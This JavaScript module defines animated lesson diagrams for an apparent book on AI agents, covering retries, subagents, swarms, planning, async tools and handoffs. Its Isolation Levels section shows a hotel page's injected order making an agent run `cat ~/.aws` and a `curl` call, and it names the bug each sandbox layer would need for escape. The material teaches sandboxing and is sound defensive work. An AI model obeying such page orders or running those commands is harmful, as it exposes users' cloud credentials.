import { ASYNC_RUN } from "./film-async.mjs";
import { ALLOWED, COMMANDS, KERNEL, ORDER, OUTPUTS, PAGE } from "./film-isolation.mjs";
import { REMOTE } from "./film-remote-agents.mjs";
import { swarmSchedule } from "./film-swarm.mjs";

// The diagrams show one mechanism at a time. The corresponding films retain the full event traces
// and alternative settings. Within a diagram, a frame changes only the cells named in that frame.
const row =(name, part) => ({ name, part });
const cell = (id, title, detail = "") => ({ id, title, detail });
const bar = (id, row, column, span, title) => ({ ...cell(id, title), row, column, span });
const stage = (name, ...frames) => ({ name, frames });
// `sequence` sends a frame's transfers one after another; `hold` keeps the sentence back while the scene moves; `then`
// names the cells whose change is an effect of what the transfers carry, so they change once those have landed;
// `cascade` lists groups of cells that follow one cause in order, a `stagger` apart, from where the pill lands or,
// where nothing travels, from the frame's start. `names` lists the cells the sentence is about, which a phone keeps
// in view over the rest of what the frame changes (lesson-diagrams.mjs, followRows).
const frame = (caption, changes = {}, { during, links = [], time, transfers = [], sequence = false, hold, then = [],
  cascade = [], names } = {}) => ({ caption, during, changes, links, time, transfers, sequence, hold, then, cascade,
  names });
const state = (status, tone = "active", detail) => ({ status, tone, detail });
const move = (from, to, text) => ({ from, to, text });
// Agent Teams' pills go by right angles: down (or up) their own column, or down it to the lane under the mailboxes,
// along the lane and up the column they go to (lesson-diagram-motion.mjs), never across another member's rows.
const down = (from, to, text) => ({ ...move(from, to, text), path: "column" });
const byLane = (from, to, text) => ({ ...move(from, to, text), path: "lane" });
// Agent Teams: a member of the team, a piece of mail in a member's mailbox, an entry in a member's Session, and a
// task on the Board's list.
const member = (id, title, part, detail = "") => ({ ...cell(id, title, detail), kind: "member", part });
const mail = (id, owner, title, text) => ({ ...cell(id, title, text), kind: "mail", member: owner });
const entry = (id, owner, role, title, text = "") => ({ ...cell(id, title, text), kind: "entry", member: owner, role });
const task = (id, title, what, needs = "") => ({ ...cell(id, title), kind: "task", what, needs });
// An Agent That Edits Itself: a version of the tool in the archive's tree, `depth` diffs from the seed, on `row`.
const version = (id, depth, row, detail) => ({ ...cell(id, id, detail), kind: "version", depth, row });
// What the self-edit tree says while a child's line grows from the parent the archive drew.
const drawn = (parent) => `${parent} is drawn as parent.`;

// The team in Programmatic Tools, as members() and expense() return it in examples/20_programmatic.py.
export const programMembers = [["eli", 310], ["bo", 275], ["cy", 420]];
export const programCode = 'total = 0\nfor person in members():\n    row = expense(member=person)\n    total = total + row["amount"]\nresult = total';
const dollars = amount => "$" + amount.toLocaleString("en-US");
const capital = name => name[0].toUpperCase() + name.slice(1);
const word = n => ["zero", "one", "two", "three", "four", "five", "six", "seven"][n] ?? String(n);
// Agent Swarm's schedule with the diagram's three slots.
const SWARM = swarmSchedule(3);
const programTotal = programMembers.reduce((sum, [, amount]) => sum + amount, 0);
// What the user asks and the model answers in examples/20_programmatic.py, as it sends and prints them.
export const programAsk = "Total the approved expenses for my team.";
export const programAnswer = `Approved total: ${dollars(programTotal)}.`;
const shown = detail => state("", "quiet", detail);
const requests = n => `${n} model request${n === 1 ? "" : "s"}`;
// A Context row says who wrote it; a Tools item is a call and what it returned.
const message = (id, role, text, prose = role === "user") => ({ ...cell(id, text), role, prose });
const called = (id, text) => ({ ...cell(id, text), kind: "call" });
const expenseCall = name => `expense(member="${name}")`;
const programCalls = [
  ["members", "members()", programMembers.map(([name]) => name).join(" · ")],
  ...programMembers.map(([name, amount]) => [name, expenseCall(name), dollars(amount)]),
];
// One call: the model's request adds its call to Context; then the call goes up to Tools and its result comes down.
const oneCall = (n, name, call, result) => {
  const said = name === "members" ? "Tools reads the members, and **the list enters Context**, which builds every later request."
    : `Tools reads them, and **${result} enters Context**.`;
  return [
    frame(n === 1 ? "Request 1: the model asks for **the member list**." : `Request ${n}: the model asks for **${capital(name)}’s expenses**.`, {
      [`l-ask-${n}`]: shown(), "l-requests": shown(requests(n)),
    }),
    frame(said, { [`l-run-${n}`]: shown(`→ ${result}`), [`l-got-${n}`]: shown() }, {
      during: said, sequence: true,
      transfers: [move(`l-ask-${n}`, `l-run-${n}`, call), move(`l-run-${n}`, `l-got-${n}`, result)],
    }),
  ];
};

// Isolation Levels: the hotel page's order, as film-isolation.mjs plays it, at the first four levels of the lesson's
// table, from the one that shares most with the machine. Each level is the command's lines over the walls between it
// and the machine's kernel, outward. An attempt goes from its line to the first wall that refuses or answers it, or on
// to the machine's kernel. Under bubblewrap and Docker a line prints what the film recorded from this runtime; gVisor and a
// microVM are not in it, so their lines say what answers the call and print nothing.
export const isolationAttempts = [
  { id: "uname", film: "kernel", pill: "uname -r", reaches: "Answers" },
  { id: "cat", film: "files", pill: "cat ~/.aws", reaches: "Reads ~/.aws" },
  { id: "curl", film: "order", pill: `curl ${ORDER}` },
];
// A level's walls run from the command outward; `sandbox` names this runtime's backend for it, whose outputs the film
// holds; `answered` is what a level this runtime lacks says of the first call and of the rest.
export const isolationLevels = [
  { id: "p", level: "Process Sandbox", examples: "bubblewrap, Seatbelt", sandbox: "bwrap", host: "answers its system calls",
    walls: [["bubblewrap", "the machine’s files, read-only; no network but a proxy"]],
    refuses: { curl: "Refused · 403" }, way: "a kernel bug" },
  { id: "c", level: "Container", examples: "Docker", sandbox: "docker", host: "answers its system calls",
    walls: [["Docker", "its image and the workspace; network off"]],
    refuses: { cat: "No such file", curl: "No network" }, way: "a kernel bug" },
  { id: "g", level: "User-Space Kernel", examples: "gVisor", host: "few system calls, from gVisor",
    walls: [["gVisor", "answers system calls itself"]], way: "a bug in gVisor first",
    answered: ["Answered by gVisor, not the machine’s kernel", "Answered by gVisor first"] },
  { id: "m", level: "MicroVM", examples: "Firecracker, Docker Sandboxes", host: "under the hypervisor",
    walls: [["Its Own Kernel", "answers every system call"], ["Hypervisor", "all it shares with the machine"]],
    way: "a bug in the hypervisor", answered: ["Answered by its own kernel, not the machine’s", "Answered by its own kernel"] },
];
// Where an attempt stops: the machine's kernel when the film recorded that it reached it, else the first wall.
export const isolationStop = (level, attempt) =>
  level.sandbox && OUTPUTS[level.sandbox][attempt.film][1] ? `${level.id}-kernel` : `${level.id}-wall-0`;
const [here, elsewhere] = [isolationLevels.filter(level => level.sandbox), isolationLevels.filter(level => !level.sandbox)];
const isolationCells = [
  { ...cell("page", "hotel.example", PAGE), kind: "page", what: "Hotel Lumen’s July invoice" },
  ...isolationLevels.flatMap(level => [
    { ...cell(`${level.id}-head`, level.level, level.examples), kind: "head", level: level.id },
    ...isolationAttempts.flatMap((attempt, index) => [
      { ...cell(`${level.id}-${attempt.id}`, COMMANDS[attempt.film]), kind: "line", level: level.id },
      { ...cell(`${level.id}-${attempt.id}-out`, "", level.sandbox ? OUTPUTS[level.sandbox][attempt.film][0]
        : level.answered[Math.min(index, 1)]), kind: "out", level: level.id, note: !level.sandbox },
    ]),
    ...level.walls.map(([title, detail], index) => ({ ...cell(`${level.id}-wall-${index}`, title, detail), kind: "wall",
      level: level.id })),
    { ...cell(`${level.id}-kernel`, "Machine’s Kernel", level.host), kind: "kernel", level: level.id },
    { ...cell(`${level.id}-way`, "Way Out", capital(level.way)), kind: "way", level: level.id },
  ]),
];
// One attempt at some of the levels: each line appears, its pill leaves from under it, where its output will stand,
// goes to where the attempt stops and lands on the status that place takes, and then the output shows.
const isolationTry = (attempt, levels, caption, during) => {
  const changes = {}, transfers = [], then = [];
  for (const level of levels) {
    const [line, stop] = [`${level.id}-${attempt.id}`, isolationStop(level, attempt)];
    const reached = stop.endsWith("-kernel");
    // What answered the attempt before at this level goes quiet, so each place shows only the attempt now running.
    for (const place of [...level.walls.map((_, index) => `${level.id}-wall-${index}`), `${level.id}-kernel`])
      if (place !== stop) changes[place] = state("", "quiet");
    changes[line] = state("", "active");
    changes[stop] = reached ? state(attempt.reaches, "active")
      : level.sandbox ? state(level.refuses[attempt.id], "bad") : state("Answers", "active");
    changes[`${line}-out`] = state("", !level.sandbox ? "quiet" : reached ? "active" : "bad");
    transfers.push({ ...move(line, stop, attempt.pill), fromAnchor: `${line}-out`, toAnchor: "status" });
    then.push(`${line}-out`);
  }
  // An attempt starts under bubblewrap and Docker. What gVisor and a microVM answered to the attempt before goes
  // quiet then, so a frame about this runtime's sandboxes shows nothing of theirs; theirs runs next, beside the
  // answers bubblewrap and Docker gave, which stay to be compared.
  if (levels.every(level => level.sandbox))
    for (const level of isolationLevels.filter(level => !levels.includes(level)))
      for (const place of [...level.walls.map((_, index) => `${level.id}-wall-${index}`), `${level.id}-kernel`])
        changes[place] = state("", "quiet");
  // While gVisor and a microVM run it, where bubblewrap and Docker stopped the same attempt keeps its word unlit, so
  // only the levels now running stand out.
  else
    for (const level of here) {
      const stop = isolationStop(level, attempt);
      changes[stop] = state(stop.endsWith("-kernel") ? attempt.reaches : level.refuses[attempt.id], "quiet");
    }
  return frame(caption, changes, { during, transfers, then });
};
const [uname, cat, curl] = isolationAttempts;
// Async Tools: a lane for each of the four tasks the figure follows: a cell, the example's tool, a bar's name and a
// lane's name.
const ASYNC_ROWS = [["page", "read_html", "Page", "Read Page"], ["sheet", "read_xls", "Sheet", "Read Sheet"],
  ["style", "read_style", "Style", "Read Style"], ["contacts", "fetch_contacts", "Contacts", "Find Contacts"]];

// Handoffs: the roles of examples/52_handoffs.py, each its section of the system prompt and the tools a request offers
// while it is active, its own and then a transfer for each role it may hand to, as the example prints them.
export const HANDOFF_ROLES = [
  ["triage", "You are triage. Hand questions about expenses and refunds to policy, and changes to the report to "
    + "writer. Do not answer yourself.", ["transfer_to_policy", "transfer_to_writer"]],
  ["policy", "You are policy. Answer from the expense policy, which read_policy returns. Hand changes to the report "
    + "to writer.", ["read_policy", "transfer_to_triage", "transfer_to_writer"]],
  ["writer", "You are writer. Change the July report with the draft tools, then say what changed.",
    ["read_draft", "add_to_draft", "transfer_to_policy"]],
];
export const HANDOFF_ANSWERS = ["It was rejected under the expense policy: hotel refunds need an itemized receipt, "
  + "and a card statement is not one.", "Added it to the July report."];
// A role, each tool it is offered, and a place of the runtime's under the three: what you wrote last, the extension's
// state, the next request and the reply's batch, one at a time.
const role = (id, section) => ({ ...cell(id, capital(id)), kind: "role", section });
const offered = (owner, name) => ({ ...cell(`${owner}-${name}`, name), kind: "tool", member: owner });
const place = (id, title, detail = "") => ({ ...cell(id, title, detail), kind: "place" });
const reply = (id, title) => ({ ...cell(id, title), kind: "reply" });
// What the active role does and what changes with it: its head and its tools light, every other role's go quiet.
const activeRole = name => Object.fromEntries(HANDOFF_ROLES.flatMap(([id, , tools]) => [
  [id, id === name ? state("Active", "active", "") : state("", "quiet", "")],
  ...tools.map(tool => [`${id}-${tool}`, state("", id === name ? "active" : "quiet", "")])]));
const roleCells = name => [name, ...HANDOFF_ROLES.find(([id]) => id === name)[2].map(tool => `${name}-${tool}`)];
const asked = (n, name, messages) => state(`Request ${n}`, "active", `${name}’s section and tools · ${messages} messages`);

export const lessonDiagrams = {
  // examples/54_retries.py: the API answers the July receipts request with 429 and retry-after: 2 and then 503, then
  // the reply, and the loop's next request with 400. The waits are the client's own (agent/model/client.py): the 2 s
  // retry-after says, and for the second retry 0.5 s doubled once, less up to a quarter at random, drawn at its
  // longest. The example’s server answers at once; here the 429 and the 503 take a second, the reply and the 400 two.
  retries: {
    title: "Sorting the July Receipts Through a 429 and a 503",
    // The figure ends in bare text, a time axis, so a line stands between it and the sentence.
    footRule: true,
    frameMs: 1750,
    columns: 9,
    ticks: ["0", "1", "2", "3", "4", "5", "6", "7", "8", "9"],
    axis: "Time (s)",
    rows: [row("Loop", "loop"), row("Model Client", "client"), row("Model API")],
    cells: [
      bar("loop-request-1", 0, 0, 7, "Request 1"),
      bar("loop-request-2", 0, 7, 2, "Request 2"),
      bar("wait-retry-after", 1, 1, 2, "Wait"),
      bar("wait-backoff", 1, 4, 1, "Wait"),
      // An attempt has no name: what the API answers is its status.
      bar("attempt-1", 2, 0, 1, ""),
      bar("attempt-2", 2, 3, 1, ""),
      bar("attempt-3", 2, 5, 2, ""),
      bar("attempt-4", 2, 7, 2, ""),
    ],
    stages: [
      stage("Retry-After",
        frame("The loop asks the model to sort the July receipts. The client sends **attempt 1**.", {
          "loop-request-1": state("Waiting"), "attempt-1": state(""),
        }, { time: 0 }),
        frame("The 429 carries **retry-after: 2**, so the client waits **exactly 2 s**, as the server asks.", {
          "attempt-1": state("429", "bad"), "wait-retry-after": state("2 s"),
        }, { time: 1, during: "The API answers **attempt 1** with a 429.", transfers: [move("attempt-1", "wait-retry-after", "retry-after: 2")] }),
        frame("The client sends **attempt 2**: the same request, byte for byte.", {
          "wait-retry-after": state("2 s", "quiet"), "attempt-2": state(""),
        }, { time: 3, during: "The client **waits 2 s**." })),
      stage("Backoff",
        frame("A **503** names no wait, so the client backs off: **1 s** for the second retry, less up to a quarter at random.", {
          "attempt-2": state("503", "bad"), "wait-backoff": state("≤1 s"),
        }, { time: 4, during: "The API answers **attempt 2** with a 503.", transfers: [move("attempt-2", "wait-backoff", "503")] }),
        frame("The client sends **attempt 3**. Two retries is its default limit, so this one is the last.", {
          "wait-backoff": state("≤1 s", "quiet"), "attempt-3": state(""),
        }, { time: 5, during: "The client **backs off**." })),
      stage("Reply",
        frame("Attempt 3 gets **the reply**. The loop sees only that reply, never the two failures.", {
          "attempt-3": state("200", "ok"), "loop-request-1": state("Reply", "ok"),
        }, { time: 7, during: "The model **writes its reply**.", transfers: [move("attempt-3", "loop-request-1", "Reply")] })),
      stage("Not retried",
        frame("The loop runs the reply’s tool call and sends **request 2**, which the client sends as attempt 1.", {
          "loop-request-2": state("Waiting"), "attempt-4": state(""),
        }, { time: 7 }),
        frame("A **400** is not retried: the same request would get the same answer. **The error reaches the loop**, which stops the run.", {
          "attempt-4": state("400", "bad"), "loop-request-2": state("Error", "bad"),
        }, { time: 9, during: "The API answers **request 2** with a 400.", transfers: [move("attempt-4", "loop-request-2", "400")] })),
    ],
  },
  // The first two groups play examples/10_subagents.py: with max_running=1 the spawn for requests is refused while
  // httpx is read; with two readers the parent waits for the requests reader, and the httpx reader, which stops
  // first, reaches it as a notice. The last group plays examples/56_async_subagents.py: a parent that never calls
  // wait_agent answers you while its travel and meals readers read, and the meals report waits on a dashed line until
  // the parent's next request, which your next message starts; the travel reader is still reading then, past the
  // axis's end. The time units are illustrative: the examples release
  // each read in turn. Each group, One at a Time too, draws the readers' lanes over the parent's, so the comparison, the
  // parent's own work, always stands in the parent's lane. tests/book_multi_agent_examples.test.mjs runs both examples
  // and compares.
  subagents: {
    title: "Two Licenses, One Child or Two at Once, Then Children Left to Run",
    // The figure ends in bare text, a time axis, so a line stands between it and the sentence.
    footRule: true,
    frameMs: 1750,
    columns: 7,
    ticks: ["0", "1", "2", "3", "4", "5", "6", "7"],
    axis: "Time (illustrative)",
    rows: [
      row("Readers"),
      row("httpx Reader"),
      row("requests Reader"),
      row("Parent", "loop"),
      row("Meals Reader"),
      row("Parent", "loop"),
      row("Parent", "loop"),
      row("Travel Reader"),
    ],
    cells: [
      bar("serial-a", 0, 0, 2, "Read httpx"),
      bar("serial-b", 0, 2, 3, "Read requests"),
      bar("serial-wait", 6, 0, 5, "wait_agent: httpx, then requests"),
      bar("serial-compare", 6, 5, 2, "Compare"),
      bar("parallel-a", 1, 0, 2, "Read httpx"),
      bar("parallel-b", 2, 0, 3, "Read requests"),
      bar("parent-wait", 3, 0, 3, "wait_agent: requests"),
      bar("parallel-compare", 3, 3, 2, "Compare"),
      // The travel reader is still reading when the axis ends, so its bar runs on past the end.
      { ...bar("talk-a", 7, 0, 7, "Read travel"), open: true },
      bar("talk-b", 4, 0, 3, "Read meals"),
      { ...bar("talk-report", 4, 3, 1, "Answer"), waiting: true },
      bar("talk-answer", 5, 0, 2, "Reply to you"),
      bar("talk-next", 5, 4, 2, "Next request"),
    ],
    stages: [
      stage("One at a time",
        frame("With **max_running = 1**, one child runs at a time: httpx takes the only slot, and **the spawn for requests is refused**.", {
          "serial-a": state("Reading"), "serial-wait": state("Spawn of requests refused", "bad"),
        }, { time: 0 }),
        frame("The parent waits for httpx, which frees the slot at 2, then **spawns the requests reader again**.", {
          "serial-a": state("Ready", "ok"), "serial-b": state("Reading"), "serial-wait": state("httpx answered", "quiet"),
        }, { time: 2, during: "**Reading httpx**" }),
        frame("At 5 the second license is ready. **The parent can compare them.**", {
          "serial-b": state("Ready", "ok"), "serial-wait": state("Both answered", "ok"), "serial-compare": state("Starts at 5"),
        }, { time: 5, during: "**Reading requests**" }),
        frame("Comparing takes two more units: **the run finishes at 7.**", {
          "serial-compare": state("Ends at 7", "ok"),
        }, { time: 7, during: "**Comparing the licenses**" })),
      stage("Two children",
        frame("With **two children**, both reads start at 0, and the parent waits for the requests reader, which turns out to be the slower one.", {
          "parallel-a": state("Reading"), "parallel-b": state("Reading"),
          "parent-wait": state("No answers yet", "quiet"),
        }, { time: 0 }),
        frame("At 2 **httpx is ready**. The parent is not waiting for it, so its answer is held for the parent’s next request.", {
          "parallel-a": state("Ready", "ok"),
        }, { time: 2, during: "**Reading both licenses**" })),
      stage("Compare",
        frame("At 3 the parent has **both licenses**: requests’ from wait_agent, httpx’s as a notice before its next request.", {
          "parallel-a": state("BSD-3-Clause", "ok"), "parallel-b": state("Apache-2.0", "ok"),
          "parallel-compare": state("Starts at 3"),
          "parent-wait": state("Both answered", "ok"),
        }, { time: 3, during: "**Finishing the second read**" }),
        frame("The same comparison ends at **5 instead of 7**. Overlapping the reads saved two units.", {
          "parallel-compare": state("Ends at 5", "ok"),
        }, { time: 5, during: "**Comparing the licenses**" })),
      stage("Without waiting",
        frame("A new task: you ask for the July **travel and meals** totals. spawn_agent returns at once, and this parent **never calls wait_agent**: it starts a reader for each and tells you so.", {
          "talk-answer": state("Replying"), "talk-a": state("Reading"), "talk-b": state("Reading"),
        }, { time: 0 }),
        frame("The parent’s reply to you is done at 2; then **it is idle** while its children read.", {
          "talk-answer": state("Replied", "ok"),
        }, { time: 2, during: "The parent **tells you** the readers have started." }),
        frame("The meals reader finishes while the parent is idle. **Its answer waits** for the parent’s next request.", {
          "talk-b": state("210.00 EUR", "ok"), "talk-report": state("Queued", "quiet"),
        }, { time: 3, during: "**The meals reader** reads its receipts." }),
        frame("You write again, and **the meals answer joins that request**, after your message.", {
          "talk-report": state("Delivered", "ok"), "talk-next": state("+ answer"),
        }, { time: 4, during: "**No request** runs the parent.", transfers: [move("talk-report", "talk-next", "Answer")] }),
        frame("The parent **never blocked**. It sent no model request from 2 to 4, so the meals answer waited for your message. Travel’s answer will join a later request the same way.", {
          "talk-next": state("210.00 EUR", "ok"), "talk-a": state("Still reading"),
        }, { time: 6, during: "The parent **reads the answer**." })),
    ],
  },
  // examples/51_agent_swarm.py: one run_swarm call over six July categories, three clerks at a time. The clerks
  // start and finish in the example's order; the hardware receipts are unreadable and that clerk fails. The bars are
  // the schedule the Run trace and the knob draw (swarmSchedule), so the three agree on every time.
  swarm: {
    title: "Six July Categories, Three Clerks at a Time",
    // The figure ends in bare text, a time axis, so a line stands between it and the sentence.
    footRule: true,
    frameMs: 1750,
    columns: SWARM.answer,
    ticks: Array.from({ length: SWARM.answer + 1 }, (_, tick) => String(tick)),
    axis: "Time (illustrative)",
    rows: [row("Parent", "loop"), row("Slot 1"), row("Slot 2"), row("Slot 3")],
    cells: [
      bar("parent-wait", 0, 0, SWARM.table, "Waiting for the table"),
      bar("parent-join", 0, SWARM.table, SWARM.answer - SWARM.table, "Answer"),
      ...[...SWARM.lanes].sort((a, b) => a.slot - b.slot || a.start - b.start)
        .map(({ item, slot, start, end }) => bar(item, slot + 1, start, end - start, capital(item))),
    ],
    stages: [
      stage("Start three",
        frame("The parent calls **run_swarm** once, with six categories. Three clerks start; **three wait** for a slot.", {
          "parent-wait": state("run_swarm · 6 items", "quiet"),
          travel: state("Reading"), meals: state("Reading"), software: state("Reading"),
        }, { time: 0 })),
      stage("A slot frees",
        frame("Meals is done at 2, and **hardware takes its slot**. No more than three clerks run at once.", {
          meals: state("171.60 EUR", "ok"), hardware: state("Reading"),
        }, { time: 2, during: "**Three clerks** read their receipts." }),
        frame("Travel is done at 3, so **training starts** in the first slot.", {
          travel: state("898.20 EUR", "ok"), training: state("Reading"),
        }, { time: 3, during: "**Three clerks** read their receipts." })),
      stage("One clerk fails",
        frame("The hardware scans are unreadable. Its clerk runs out of requests; **its row is an error**, and office takes the slot.", {
          hardware: state("Unreadable", "bad"), office: state("Reading"),
        }, { time: 4, during: "The hardware clerk reads **its scans** again." }),
        frame("Software and office finish by 6. The failure **stopped no other clerk**.", {
          software: state("178.00 EUR", "ok"), office: state("103.45 EUR", "ok"),
        }, { time: 6, during: "**Three clerks** read their receipts." }),
        frame("Training is done at 7. **The first slot ran longest**: travel, then training.", {
          training: state("450.00 EUR", "ok"),
        }, { time: 7, during: "**Training** reads on alone." })),
      stage("Join",
        // The parent's wait ends with the table it waited for, once the table has landed.
        frame("Every clerk has stopped, so the parent gets **one table of six rows**, in item order.", {
          "parent-wait": state("6 rows", "ok"), "parent-join": state("Reading"),
        }, { time: SWARM.table, transfers: [move("training", "parent-join", "Table · 6 rows")],
          then: ["parent-wait"] }),
        frame("Five totals and one error. Elapsed time follows **the busiest slot**; cost is all 12 clerk requests and the parent’s 2.", {
          "parent-join": state("5 of 6 totals", "ok"),
        }, { time: SWARM.answer, during: "The parent **reads the table**." })),
    ],
  },
  // examples/18_planning.py, frame by frame: steps a and b read sources A and B, and compare needs both. is_fresh
  // accepts a read that runs through September 30. A's first export stops on August 31, so a fails and the
  // comparison is refused; revising a resets a and compare, b stays verified, and the refreshed A passes.
  // tests/book_multi_agent_examples.test.mjs runs the example and compares.
  planning: {
    title: "Two Expense Sources, Checked for July to September",
    cells: [
      cell("source-a", "Read Source A", "Expense records"),
      cell("source-b", "Read Source B", "Expense records"),
      cell("compare", "Compare Totals"),
    ],
    links: [["source-a", "compare"], ["source-b", "compare"]],
    stages: [
      stage("Source records",
        frame("Both sources must cover **July through September** before their totals can be compared.", {
          compare: state("Waiting for both reads", "quiet"),
        })),
      stage("Date checks",
        frame("A’s read runs without error, but its export stops on **August 31**, so **its check fails**.", {
          "source-a": { ...state("Check failed", "bad", "Through August 31"), coverage: 2 / 3 },
        }, { during: "**Checking A’s dates**" }),
        frame("B reaches **September 30** and passes. Only one of the two reads is verified.", {
          "source-b": { ...state("Verified", "ok", "Through September 30"), coverage: 1 },
          compare: state("Waiting for Source A", "quiet"),
        }, { links: [1], during: "**Checking B’s dates**" })),
      stage("Refused",
        frame("The model asks for the comparison anyway. **The plan refuses it**, so its tool never runs.", {
          compare: state("Refused", "bad", "dependencies are not verified"),
        }, { links: [1] })),
      stage("Refresh",
        frame("The model revises A to read a fresh export, which resets A and the comparison. **B’s verified read stands**.", {
          "source-a": { ...state("Pending", "quiet", "Revised: a fresh export"), coverage: 0 },
          compare: state("Waiting for Source A", "quiet", ""),
        }, { links: [1], during: "**Revising A**" })),
      stage("Comparison",
        frame("The fresh export reaches **September 30** and passes. With both reads verified, the comparison can start.", {
          "source-a": { ...state("Verified", "ok", "Through September 30"), coverage: 1 }, compare: state("Ready"),
        }, { links: [0, 1], during: "**Checking A’s dates**" }),
        frame("The totals agree, **$18,240 in each source**, so the comparison passes its check too.", {
          compare: state("Verified", "ok", "$18,240 each"),
        }, { links: [0, 1] })),
    ],
  },
  program: {
    title: "One Total for Three Team Members’ Expenses",
    // For a title set outside the figure: what the figure compares.
    code: programCode,
    cells: [
      message("l-user", "user", programAsk),
      ...programCalls.flatMap(([, call, result], index) => [
        message(`l-ask-${index + 1}`, "assistant", `tool_calls: ${call}`),
        called(`l-run-${index + 1}`, call),
        message(`l-got-${index + 1}`, "tool", result),
      ]),
      message("l-sum", "assistant", `${programMembers.map(([, amount]) => dollars(amount)).join(" + ")} = ${dollars(programTotal)}`),
      { ...cell("l-requests", "", requests(0)), kind: "count" },
      message("r-user", "user", programAsk),
      message("r-ask", "assistant", "tool_calls: run_program(code)"),
      { ...cell("r-run", "run_program(code)"), kind: "program" },
      message("r-got", "tool", `${dollars(programTotal)} · ${programCalls.length} calls`),
      message("r-answer", "assistant", programAnswer, true),
      { ...cell("r-requests", "", requests(0)), kind: "count" },
    ],
    stages: [
      stage("One call at a time",
        frame(`The user asks for **one total** for ${word(programMembers.length)} team members’ approved expenses.`, { "l-user": shown() }),
        ...programCalls.flatMap(([name, call, result], index) => oneCall(index + 1, name, call, result)),
        frame(`Request ${programCalls.length + 1}: the model adds the ${word(programMembers.length)} amounts **itself**.`, {
          "l-sum": shown(), "l-requests": shown(requests(programCalls.length + 1)),
        })),
      stage("One program",
        frame("The same task again. This time the model writes **one program**.", { "r-user": shown() },
          { during: "The same task again. This time the model writes **one program**.", hold: 900 }),
        frame("Request 1: the model asks Tools to **run the program**.", { "r-ask": shown(), "r-requests": shown(requests(1)) }),
        frame("Tools runs the program. The program calls members() and expense() **itself**.", { "r-run": shown() }, {
          during: "Tools runs the program. The program calls members() and expense() **itself**.",
          transfers: [move("r-ask", "r-run", "run_program(code)")],
        }),
        frame(`**Only its result** enters Context: the total and ${word(programCalls.length)} calls.`, { "r-got": shown() }, {
          during: `**Only its result** enters Context: the total and ${word(programCalls.length)} calls.`,
          transfers: [move("r-run", "r-got", `${dollars(programTotal)} · ${programCalls.length} calls`)],
        }),
        frame("Request 2: the model **answers**.", { "r-answer": shown(), "r-requests": shown(requests(2)) })),
      // The five, then the two, as the sentence says them: on a phone, where the two columns stand apart, the view ends
      // on the two (followCells), and the five has stood in view since request 5.
      stage("Compare",
        frame(`The same ${dollars(programTotal)}: **${word(programCalls.length + 1)} requests** with every row in Context, or **two** with only the result.`, {
          "l-requests": state("", "active", requests(programCalls.length + 1)), "r-requests": state("", "active", requests(2)),
        }, { cascade: [["l-requests"], ["r-requests"]] })),
    ],
  },
  // examples/15_async_tools.py, on an illustrative clock (ASYNC_RUN in film-async.mjs): the page read is slow, the
  // contact lookup starts while it still runs, and a read that finishes while a request is out waits for the next.
  async: {
    title: "The Contact Lookup Starts Before the Page Is Read",
    // The figure ends in bare text, a time axis, so a line stands between it and the sentence.
    footRule: true,
    frameMs: 1900,
    columns: 12,
    ticks: ["0", "1", "2", "3", "4", "5", "6", "7", "8", "9", "10", "11", "12"],
    axis: "Time (s), illustrative",
    rows: [row("Model"), ...ASYNC_ROWS.map(([, , , name]) => row(name))],
    cells: [
      ...ASYNC_RUN.requests.slice(0, 5).flatMap(({ at: [start, end], waits }, index) => [
        bar(`request-${index + 1}`, 0, start, end - start, `Request ${index + 1}`),
        ...(waits ? [{ ...bar(`request-${index + 1}-wait`, 0, waits[0], waits[1] - waits[0], "wait_tasks"), waiting: true }]
          : []),
      ]),
      ...ASYNC_ROWS.map(([id, tool, title], index) => {
        const [start, end] = ASYNC_RUN.tasks[tool];
        return bar(id, index + 1, start, end - start, title);
      }),
      // A result done while a request is out waits on a dashed line until the next request takes it. The line has no
      // name: it reads Queued only from the frame that queues the result.
      ...[["style", "read_style"], ["contacts", "fetch_contacts"]].map(([id, tool]) => {
        const end = ASYNC_RUN.tasks[tool][1];
        const taken = ASYNC_RUN.requests.find((request) => request.inbox.includes(tool)).at[0];
        return { ...bar(`${id}-wait`, ASYNC_ROWS.findIndex((item) => item[0] === id) + 1, end, taken - end, ""),
          waiting: true };
      }),
    ],
    stages: [
      stage("File reads",
        frame("For the event announcement, the model asks for **three file reads**.", {
          "request-1": state("Choosing reads"),
        }, { time: 0 }),
        frame("Each read returns **a task ID** at once, so request 2 goes out while all three run.", {
          "request-1": state("Sent", "ok"), "request-2": state("3 IDs"),
          page: state("Running"), sheet: state("Running"), style: state("Running"),
        }, { time: 3, during: "The model **chooses the reads**." }),
        frame("Nothing has finished, so the model calls **wait_tasks**, which returns when **any one** read is done.", {
          "request-2": state("Waits", "ok"), "request-2-wait": state(""),
        }, { time: 4 })),
      stage("Overlap",
        frame("The sheet finishes at 5, and **request 3 starts with it**. The page and style are still running.", {
          sheet: state("Delivered", "ok"), "request-3": state("Sheet"),
        }, { time: 5, during: "**The sheet** joins request 3.", transfers: [move("sheet", "request-3", "Sheet")] }),
        frame("Style finishes at 6, after request 3 was sent, so **style waits for request 4**.", {
          style: state("Ready", "quiet"), "style-wait": state("Queued"),
        }, { time: 6 }),
        frame("Request 3 asks for **contacts from the sheet**, and the lookup starts while **the page is still being read**.", {
          "request-3": state("Contacts", "ok"), contacts: state("Running"),
        }, { time: 8 })),
      stage("Next requests",
        frame("**Style enters request 4**. With no page yet, the model **waits** again.", {
          style: state("Delivered", "ok"), "style-wait": state("", "quiet"), "request-4": state("Style"),
        }, { time: 8, during: "**Style** joins request 4.", transfers: [
          { ...move("style", "request-4", "Style"), fromAnchor: "style-wait" },
        ] }),
        frame("The page finishes at 10 and **enters request 5**. The contact lookup is still running.", {
          "request-4": state("Waits", "ok"), "request-4-wait": state(""),
          page: state("Delivered", "ok"), "request-5": state("Page"),
        }, { time: 10, during: "**The page** joins request 5.", transfers: [move("page", "request-5", "Page")] }),
        frame("Request 5, with the page, **asks for the PDF**. The contacts finish at 11, after request 5 was sent, so they **wait for the next request**.", {
          contacts: state("Ready", "quiet"), "contacts-wait": state("Queued"), "request-5": state("PDF", "ok"),
        }, { time: 12 })),
    ],
  },
  // examples/53_agent_team.py, frame by frame: a lead, a checker and a drafter over one Board, with max_running=1, so
  // one teammate runs at a time. The checker's claim of T3 is refused and it goes idle; the drafter claims and
  // publishes T1 and T2, then messages the checker, which is idle: the message waits for the run slot, then starts the
  // checker's second run on the same Session, which claims and publishes T3. A slot passes to the teammate waiting for
  // it in the frame its run ends, as Team._next does, and the lead's runs take none. Each run that ends reaches the lead
  // as an idle notice, through the lead's mailbox into its Session, and wakes the lead: twice it has nothing to do and
